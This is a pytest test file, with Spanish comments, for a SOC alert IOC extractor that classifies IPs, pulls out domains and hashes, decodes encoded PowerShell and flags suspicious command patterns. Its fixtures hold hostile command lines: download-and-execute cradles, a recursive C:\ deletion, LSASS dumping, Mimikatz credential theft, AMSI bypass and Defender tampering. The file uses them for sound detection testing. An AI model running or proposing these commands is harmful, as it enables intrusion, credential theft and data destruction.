"""Pruebas de ``ioc_extractor.py``: filtrado de IPs no públicas, hashes, dominios y PowerShell."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest

from automation.tests.alert_factory import (
    OTHER_PUBLIC_IP,
    PUBLIC_IP,
    SHA256_A,
    SHA256_B,
    encode_powershell,
    lsass_alert,
    make_alert,
    powershell_alert,
    registry_alert,
    ssh_alert,
    task_4698_alert,
)
from automation.triage_engine.ioc_extractor import (
    INDICATOR_LABELS,
    MAX_DECODED_CHARS,
    MAX_ITEMS_PER_TYPE,
    classify_ip,
    decode_powershell_encoded_command,
    extract_iocs,
    find_command_indicators,
    is_public_ip,
    normalize_domain,
    parse_task_content,
)

EN_DASH = chr(0x2013)
EM_DASH = chr(0x2014)


@pytest.mark.parametrize(
    ("value", "reason"),
    [
        ("10.0.0.15", "RFC 1918"),
        ("10.255.255.255", "RFC 1918"),
        ("172.16.0.1", "RFC 1918"),
        ("172.19.0.6", "RFC 1918"),
        ("172.31.255.254", "RFC 1918"),
        ("192.168.0.1", "RFC 1918"),
        ("192.168.56.101", "RFC 1918"),
        ("127.0.0.1", "loopback"),
        ("127.255.255.254", "loopback"),
        ("::1", "loopback"),
        ("169.254.1.1", "link-local"),
        ("fe80::1", "link-local"),
        ("fe80::1%eth0", "link-local"),
        ("224.0.0.1", "multicast"),
        ("239.255.255.250", "multicast"),
        ("ff02::1", "multicast"),
        ("100.64.0.1", "CGNAT"),
        ("100.127.255.254", "CGNAT"),
        ("0.0.0.0", "no especificada"),
        ("::", "no especificada"),
        ("240.0.0.1", "reservada"),
        ("255.255.255.255", "reservada"),
        ("192.0.2.1", "privada o de uso especial"),
        ("198.51.100.7", "privada o de uso especial"),
        ("203.0.113.9", "privada o de uso especial"),
        ("fd00::1", "privada o de uso especial"),
        ("2001:db8::1", "privada o de uso especial"),
        ("::ffff:10.0.0.1", "RFC 1918"),
        ("::ffff:127.0.0.1", "loopback"),
        ("[::1]", "loopback"),
    ],
)
def test_non_public_ranges_are_classified_and_discarded(value: str, reason: str) -> None:
    classified = classify_ip(value)

    assert classified is not None
    assert classified.is_public is False
    assert reason in classified.reason
    assert is_public_ip(value) is False


@pytest.mark.parametrize(
    "value",
    [
        "8.8.8.8",
        PUBLIC_IP,
        OTHER_PUBLIC_IP,
        "172.15.255.255",  # justo por debajo de 172.16.0.0/12
        "172.32.0.1",  # justo por encima
        "192.167.255.255",
        "192.169.0.1",
        "11.0.0.1",
        "9.255.255.255",
        "100.128.0.1",  # fuera de 100.64.0.0/10
        "2606:4700:4700::1111",
        "'8.8.8.8'",
        "(8.8.8.8),",
    ],
)
def test_public_addresses_are_kept(value: str) -> None:
    classified = classify_ip(value)

    assert classified is not None
    assert classified.is_public is True
    assert is_public_ip(value) is True


def test_ipv4_mapped_ipv6_is_classified_as_the_embedded_ipv4() -> None:
    classified = classify_ip("::ffff:8.8.8.8")
    assert classified is not None
    assert classified.address == "8.8.8.8"
    assert classified.is_public is True


@pytest.mark.parametrize(
    "value",
    ["", "   ", "any", "-", "no-es-ip", "999.1.1.1", "1.2.3", "01.02.03.04", "1.2.3.4.5", None, 42],
)
def test_invalid_values_are_not_ip_addresses(value: object) -> None:
    assert classify_ip(value) is None
    assert is_public_ip(value) is False


def test_structured_ip_fields_split_public_from_non_public() -> None:
    alert = make_alert(
        data={"srcip": PUBLIC_IP, "dstip": "10.10.20.5", "src_ip": PUBLIC_IP},
        eventdata={
            "sourceIp": "192.168.56.101",
            "destinationIp": OTHER_PUBLIC_IP,
            "ipAddress": "-",
        },
    )

    iocs = extract_iocs(alert)

    assert iocs.public_ips == [PUBLIC_IP, OTHER_PUBLIC_IP]  # sin duplicados, en orden
    assert {ip.address for ip in iocs.non_public_ips} == {"10.10.20.5", "192.168.56.101"}


def test_agent_ip_is_never_an_indicator() -> None:
    alert = make_alert()
    alert["agent"]["ip"] = OTHER_PUBLIC_IP

    iocs = extract_iocs(alert)

    assert iocs.public_ips == []
    assert iocs.non_public_ips == []


def test_only_private_ips_in_ssh_alert_produce_no_external_candidates() -> None:
    iocs = extract_iocs(ssh_alert(srcip="172.19.0.6"))

    assert iocs.public_ips == []
    assert [ip.address for ip in iocs.non_public_ips] == ["172.19.0.6"]
    assert "RFC 1918" in iocs.non_public_ips[0].reason


def test_public_ssh_source_is_extracted_once_from_srcip_and_full_log() -> None:
    iocs = extract_iocs(ssh_alert(srcip=PUBLIC_IP))
    assert iocs.public_ips == [PUBLIC_IP]


def test_windows_full_log_is_not_scanned_but_syslog_is() -> None:
    noisy = "FileVersion: 15.11.4.2 y una IP 45.33.32.156"
    windows = make_alert(full_log=noisy)
    linux = make_alert(decoder="sshd", full_log=noisy, location="/var/log/auth.log")

    assert extract_iocs(windows).public_ips == []
    assert extract_iocs(linux).public_ips == [OTHER_PUBLIC_IP]


@pytest.mark.parametrize(
    "text",
    [
        "tool.exe --version 15.11.4.2",
        "Product Version: 8.8.4.4",
        "FileVersion=15.11.4.2",
        "app v1.2.3.4",
        "ver. 9.9.9.9",
        "build 10.0.26100.9278",
        "1.2.3.4.5",
        "999.1.1.1",
        "1.2.3.256",
        "01.2.3.4",
        "name1.2.3.4",
        "1.2.3.4abc",
    ],
)
def test_version_numbers_and_malformed_addresses_in_text_are_ignored(text: str) -> None:
    alert = powershell_alert(f"cmd.exe /c {text}", sha256=None)
    assert extract_iocs(alert).public_ips == []


def test_ips_in_command_lines_and_urls_are_found() -> None:
    alert = powershell_alert(
        "powershell.exe -c Invoke-WebRequest http://185.220.101.9/a.ps1 "
        "-OutFile x; ping 192.168.1.20, 8.8.8.8.",
        sha256=None,
    )

    iocs = extract_iocs(alert)

    assert iocs.public_ips == ["185.220.101.9", "8.8.8.8"]
    assert [ip.address for ip in iocs.non_public_ips] == ["192.168.1.20"]


def test_url_hosts_become_domains_and_ip_hosts_become_ips() -> None:
    alert = powershell_alert(
        "powershell.exe iwr https://User:pw@Evil.Example.com:8443/p.ps1; "
        "curl http://[2606:4700:4700::1111]/x; wget http://intranet.local/y; "
        "iwr http://dc01.corp.local/z; iwr http://localhost:8080/",
        sha256=None,
    )

    iocs = extract_iocs(alert)

    assert iocs.domains == ["evil.example.com"]
    assert iocs.public_ips == ["2606:4700:4700::1111"]


def test_bare_file_names_are_not_domains() -> None:
    alert = powershell_alert(
        r"powershell.exe -File C:\Users\Public\payload.ps1 System.Net.WebClient cmd.exe",
        sha256=None,
    )
    assert extract_iocs(alert).domains == []


def test_sysmon_dns_and_network_events() -> None:
    alert = make_alert(
        eventdata={
            "queryName": "Updates.Example.NET.",
            "queryResults": f"type: 5 cdn.example.net;::ffff:{OTHER_PUBLIC_IP};::ffff:10.0.0.9;",
            "destinationHostname": "api.example.org",
            "destinationIp": PUBLIC_IP,
        }
    )

    iocs = extract_iocs(alert)

    assert iocs.domains == ["updates.example.net", "api.example.org", "cdn.example.net"]
    assert iocs.public_ips == [PUBLIC_IP, OTHER_PUBLIC_IP]
    assert [ip.address for ip in iocs.non_public_ips] == ["10.0.0.9"]


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("Evil.Example.com.", "evil.example.com"),
        ("sub.domain.example.co.uk", "sub.domain.example.co.uk"),
        ("xn--80ak6aa92e.com", "xn--80ak6aa92e.com"),
        ("localhost", None),
        ("server.local", None),
        ("dc01.corp.local", None),
        ("host.lan", None),
        ("nombre-sin-punto", None),
        ("a..b.com", None),
        ("-malo.com", None),
        ("1.2.3.4", None),
        ("5.4.3.2.in-addr.arpa", None),
        ("", None),
        (None, None),
        (123, None),
    ],
)
def test_normalize_domain(value: object, expected: str | None) -> None:
    assert normalize_domain(value) == expected


def test_sha256_is_extracted_from_sysmon_hashes_lowercased_and_deduplicated() -> None:
    alert = make_alert(
        eventdata={
            "hashes": (
                f"MD5={'c' * 32},SHA256={SHA256_A.upper()},IMPHASH={'d' * 32},"
                f"SHA256={SHA256_B},SHA256={SHA256_A}"
            )
        }
    )

    assert extract_iocs(alert).sha256_hashes == [SHA256_A, SHA256_B]


def test_invalid_hash_lengths_are_ignored() -> None:
    alert = make_alert(
        eventdata={"hashes": f"SHA256={'a' * 63},SHA256={'b' * 65},MD5={'c' * 32}", "sha256": "xyz"}
    )
    assert extract_iocs(alert).sha256_hashes == []


def test_sha256_from_direct_and_syscheck_fields() -> None:
    alert = make_alert(eventdata={"sha256": SHA256_A})
    alert["syscheck"] = {"sha256_after": SHA256_B.upper()}

    assert extract_iocs(alert).sha256_hashes == [SHA256_A, SHA256_B.lower()]


def test_command_lines_are_collected_with_indicators() -> None:
    script = encode_powershell('Write-Output "hola"')
    alert = powershell_alert(
        f"powershell.exe -NoProfile -ExecutionPolicy Bypass -w hidden -EncodedCommand {script}"
    )

    iocs = extract_iocs(alert)
    by_field = {c.field: c for c in iocs.commands}

    assert set(by_field) == {"commandLine", "parentCommandLine"}
    assert {"encoded_command", "execution_policy_bypass", "hidden_window"} <= set(
        by_field["commandLine"].indicators
    )
    assert by_field["parentCommandLine"].indicators == ()


def test_registry_details_are_a_command_only_for_run_keys() -> None:
    run_key = extract_iocs(registry_alert())
    other_key = extract_iocs(
        registry_alert(
            target_object=r"HKLM\SOFTWARE\Vendor\Settings\Flag", details="DWORD (0x00000001)"
        )
    )

    assert [c.field for c in run_key.commands] == ["details"]
    assert other_key.commands == []


def test_task_actions_are_extracted_from_escaped_xml() -> None:
    alert = task_4698_alert(
        command=r"C:\Windows\System32\cmd.exe",
        arguments=f"/c curl http://{PUBLIC_IP}/p.exe -o %TEMP%\\p.exe",
    )

    iocs = extract_iocs(alert)

    assert [c.field for c in iocs.commands] == ["taskContent.Command", "taskContent.Arguments"]
    assert iocs.public_ips == [PUBLIC_IP]
    assert "download_cradle" in iocs.commands[1].indicators


def test_long_commands_are_truncated_for_display_but_scanned_in_full() -> None:
    command = "powershell.exe -c " + "A" * 2500 + f" http://{OTHER_PUBLIC_IP}/x"
    iocs = extract_iocs(powershell_alert(command, sha256=None))

    shown = next(c for c in iocs.commands if c.field == "commandLine")
    assert shown.truncated is True
    assert len(shown.text) == 2000
    assert iocs.public_ips == [OTHER_PUBLIC_IP]


def test_lists_are_capped_per_type() -> None:
    many = " ".join(f"http://1.2.3.{n}/x" for n in range(1, 250))
    iocs = extract_iocs(powershell_alert(f"powershell.exe {many}", sha256=None))
    assert len(iocs.public_ips) == MAX_ITEMS_PER_TYPE


def test_non_mapping_input_yields_empty_iocs() -> None:
    iocs = extract_iocs("no es un diccionario")  # type: ignore[arg-type]
    assert iocs.public_ips == []
    assert iocs.commands == []


def test_iocs_serialize_to_json() -> None:
    alert = powershell_alert(
        f"powershell.exe -enc {encode_powershell('Get-Date')} http://{PUBLIC_IP}/a"
    )
    data = extract_iocs(alert).to_dict()

    encoded = json.dumps(data)

    assert PUBLIC_IP in encoded
    assert data["decoded_powershell"][0]["text"] == "Get-Date"
    assert data["sha256_hashes"] == [SHA256_A]


# ----------------------------------------------------------- decodificación de PowerShell


@pytest.mark.parametrize(
    "flag",
    [
        "-EncodedCommand",
        "-encodedcommand",
        "-ENCODEDCOMMAND",
        "-enc",
        "-en",
        "-ec",
        "-e",
        "-enco",
        "/enc",
        "/EncodedCommand",
        f"{EM_DASH}enc",
        f"{EN_DASH}ec",
    ],
)
def test_powershell_flags_and_abbreviations_are_decoded(flag: str) -> None:
    script = 'Write-Output "SOC-LAB"; whoami.exe'
    decoded = decode_powershell_encoded_command(
        f"powershell.exe -NoProfile {flag} {encode_powershell(script)}"
    )

    assert decoded is not None
    assert decoded.text == script
    assert decoded.flag.lower().lstrip("-/" + EN_DASH + EM_DASH).startswith("e")


@pytest.mark.parametrize("quote", ['"', "'", '\\"'])
def test_quoted_base64_token_is_decoded(quote: str) -> None:
    token = encode_powershell("Get-Process")
    decoded = decode_powershell_encoded_command(f"pwsh -enc {quote}{token}{quote}")
    assert decoded is not None
    assert decoded.text == "Get-Process"
    assert decoded.encoded_chars == len(token)


def test_only_the_first_encoded_argument_is_decoded() -> None:
    first, second = encode_powershell("Get-Date"), encode_powershell("Get-Process")
    decoded = decode_powershell_encoded_command(f"powershell -enc {first} -enc {second}")
    assert decoded is not None
    assert decoded.text == "Get-Date"


@pytest.mark.parametrize(
    "command_line",
    [
        "powershell.exe -ExecutionPolicy Bypass -File script.ps1",
        "powershell.exe -Command Get-Date",
        "powershell.exe -enc corto",
        "powershell.exe -enc ABCDEFGHIJKLMNOPQ",  # Base64 con longitud imposible
        "powershell.exe -enc " + "A" * 20,  # 15 bytes: no puede ser UTF-16LE
        "",
    ],
)
def test_non_decodable_commands_return_none(command_line: str) -> None:
    assert decode_powershell_encoded_command(command_line) is None


def test_base64_of_non_utf16_content_is_not_shown_as_text() -> None:
    import base64

    ascii_b64 = base64.b64encode(b"Write-Output hello world!!").decode("ascii")
    assert decode_powershell_encoded_command(f"powershell -enc {ascii_b64}") is None


def test_non_powershell_command_is_not_decoded_unless_the_event_identifies_powershell() -> None:
    line = f"git.exe commit -e {encode_powershell('Get-Date')}"
    assert decode_powershell_encoded_command(line) is None
    assert decode_powershell_encoded_command(line, assume_powershell=True) is not None


def test_renamed_powershell_binary_is_decoded_through_original_file_name() -> None:
    script = "Get-Date"
    alert = powershell_alert(
        f"C:\\Users\\Public\\svc.exe -e {encode_powershell(script)}",
        image=r"C:\Users\Public\svc.exe",
        sha256=None,
    )

    iocs = extract_iocs(alert)

    assert [d.text for d in iocs.decoded_powershell] == [script]


def test_decoded_content_is_sanitized_and_truncated() -> None:
    script = "Write-Host \x1b[31mrojo\x1b[0m\x07"
    decoded = decode_powershell_encoded_command(f"powershell -enc {encode_powershell(script)}")
    assert decoded is not None
    assert "\x1b" not in decoded.text
    assert "\x07" not in decoded.text

    long_script = "Write-Output '" + "x" * (MAX_DECODED_CHARS + 500) + "'"
    long_decoded = decode_powershell_encoded_command(
        f"powershell -enc {encode_powershell(long_script)}"
    )
    assert long_decoded is not None
    assert long_decoded.truncated is True
    assert len(long_decoded.text) == MAX_DECODED_CHARS


def test_decoding_never_executes_anything(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    def _forbidden(*_args: object, **_kwargs: object) -> None:
        raise AssertionError("No se debe lanzar ningún proceso al decodificar.")

    monkeypatch.setattr(subprocess, "Popen", _forbidden)
    marker = tmp_path / "pwned.txt"
    script = f"New-Item -Path '{marker}' -ItemType File; Remove-Item C:\\ -Recurse"

    decoded = decode_powershell_encoded_command(f"powershell -enc {encode_powershell(script)}")

    assert decoded is not None
    assert decoded.text == script  # es solo texto
    assert not marker.exists()


def test_decoded_content_feeds_ioc_extraction_and_indicators() -> None:
    script = f"IEX (New-Object Net.WebClient).DownloadString('http://{OTHER_PUBLIC_IP}/a.ps1')"
    iocs = extract_iocs(powershell_alert(f"powershell -nop -enc {encode_powershell(script)}"))

    (decoded,) = iocs.decoded_powershell
    assert {"invoke_expression", "download_cradle"} <= set(decoded.indicators)
    assert "encoded_command" not in decoded.indicators
    assert iocs.public_ips == [OTHER_PUBLIC_IP]


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("powershell -ExecutionPolicy Bypass -File a.ps1", {"execution_policy_bypass"}),
        ("powershell -ep bypass", {"execution_policy_bypass"}),
        ("powershell -WindowStyle Hidden -c 1", {"hidden_window"}),
        ("powershell -w hidden", {"hidden_window"}),
        ("IEX $x; Invoke-Expression $y", {"invoke_expression"}),
        ("(New-Object Net.WebClient).DownloadFile('a','b')", {"download_cradle"}),
        ("Invoke-WebRequest -Uri x", {"download_cradle"}),
        ("[Convert]::FromBase64String($a)", {"nested_base64"}),
        ("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", {"amsi_reference"}),
        ("Invoke-Mimikatz -DumpCreds", {"credential_tool"}),
        ("sekurlsa::logonpasswords", {"credential_tool"}),
        ("Add-MpPreference -ExclusionPath C:\\x", {"defender_tampering"}),
        ("Set-MpPreference -DisableRealtimeMonitoring $true", {"defender_tampering"}),
        ("rundll32 comsvcs.dll, MiniDump 620 out.dmp full", {"lsass_dump"}),
        ("procdump -ma lsass.exe lsass.dmp", {"lsass_dump"}),
        (r"C:\Users\Public\x.exe", {"user_writable_path"}),
        (r"C:\Users\corp_user\AppData\Local\Temp\x.cmd", {"user_writable_path"}),
        ("%TEMP%\\a.cmd", {"user_writable_path"}),
        (r"C:\Windows\System32\notepad.exe", set()),
        ("whoami /all", set()),
    ],
)
def test_command_indicators(text: str, expected: set[str]) -> None:
    found = set(find_command_indicators(text))
    assert expected <= found
    if not expected:
        assert found == set()
    assert found <= set(INDICATOR_LABELS)


def test_parse_task_content_unescapes_entities() -> None:
    xml = (
        "&lt;Task&gt;&lt;UserId&gt;S-1-5-18&lt;/UserId&gt;&lt;RunLevel&gt;HighestAvailable"
        "&lt;/RunLevel&gt;&lt;Command&gt;C:\\x.exe&lt;/Command&gt;"
        "&lt;Arguments&gt;-a &amp;amp; b&lt;/Arguments&gt;&lt;/Task&gt;"
    )

    parsed = parse_task_content(xml)

    assert parsed["UserId"] == ["S-1-5-18"]
    assert parsed["RunLevel"] == ["HighestAvailable"]
    assert parsed["Command"] == ["C:\\x.exe"]
    assert parsed["Arguments"] == ["-a &amp; b"]


def test_blank_decoded_script_is_not_reported() -> None:
    blank = encode_powershell("   \t  ")
    assert decode_powershell_encoded_command(f"powershell -enc {blank}") is None


def test_lsass_alert_has_no_external_indicators() -> None:
    iocs = extract_iocs(lsass_alert())
    assert iocs.public_ips == []
    assert iocs.sha256_hashes == []
    assert iocs.domains == []
